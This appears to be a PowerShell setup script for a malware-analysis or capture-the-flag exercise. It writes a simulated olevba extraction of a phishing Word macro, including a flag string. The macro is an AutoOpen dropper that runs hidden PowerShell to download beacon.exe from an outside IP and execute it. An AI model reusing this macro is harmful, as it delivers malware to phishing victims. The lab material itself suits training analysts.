# T1566.001 Setup Script (Windows)
# Scenario: Simulated output of 'olevba' extracting a malicious macro from a Spearphishing Word Document.
$AnalysisDir = "C:\Users\Public\Desktop\MalwareAnalysis"
if (-not (Test-Path $AnalysisDir)) { New-Item -Path $AnalysisDir -ItemType Directory -Force | Out-Null }

$VbaOutput = "$AnalysisDir\extracted_vba_macro.txt"
$Content = @"
-------------------------------------------------------------------------------
VBA MACRO ThisDocument.cls 
in file: Invoice_Overdue_774.docm
-------------------------------------------------------------------------------
Sub AutoOpen()
    Dim payload As String
    Dim shellObj As Object
    ' Decrypting C2 Payload
    payload = "powershell.exe -w hidden -c (New-Object Net.WebClient).DownloadFile('http://10.99.0.55/beacon.exe', '%TEMP%\beacon.exe'); Start-Process '%TEMP%\beacon.exe'"
    Set shellObj = CreateObject("WScript.Shell")
    shellObj.Run payload, 0, False
    ' flag{malicious_macro_vba_1566}
End Sub
"@
Set-Content -Path $VbaOutput -Value $Content
Write-Host "T1566.001 Setup Complete."